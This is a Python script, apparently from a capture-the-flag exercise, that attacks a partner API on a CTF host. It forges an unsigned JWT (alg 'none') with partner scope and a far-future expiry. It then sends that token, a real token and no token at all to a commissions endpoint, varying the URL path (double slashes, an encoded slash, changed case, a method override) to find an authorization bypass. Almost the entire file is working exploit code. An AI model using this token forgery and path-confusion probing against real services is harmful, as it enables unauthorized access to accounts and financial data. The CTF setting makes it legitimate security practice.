import json, urllib.request, urllib.error, time, base64
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
ptok=open("/tmp/argus_ctf_ferrymoor/partner_token_fresh.txt").read().strip()
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
none_hdr=b64(b'{"alg":"none","kid":"fm-partner-f","typ":"JWT"}')
none_pl=b64(json.dumps({"exp":9999999999,"iat":1797874486,"scope":"partner","sub":"PA-3RYPFXUC"},separators=(",",":")).encode())
none_tok=none_hdr+"."+none_pl+"."
def req(path,token):
    h={"Accept":"application/json","User-Agent":"argus/1.0"}
    if token: h["Authorization"]="Bearer "+token
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
Q="?partner=PA-3RYPFXUC"
variants=[
 f"/api/partner/v1/commissions{Q}",
 f"/api/partner/v1/commissions/{Q}",
 f"/api/partner/v1/commissions/{Q}",
 f"/api/partner/v1//commissions{Q}",
 f"/api//partner/v1/commissions{Q}",
 f"/api/partner/v1/commissions%2f{Q}",
 f"/API/partner/v1/commissions{Q}",
 f"/api/partner/v1/commissions{Q}&_method=GET",
 f"/api/partner/v1/commissions{Q}#x",
]
for p in variants:
    s1,b1=req(p,none_tok); s2,b2=req(p,ptok); s3,b3=req(p,None)
    print(f"{p[:58]:60s} none->{s1} {b1[:55]:55s} own->{s2} noneauth->{s3}")
    time.sleep(0.4)
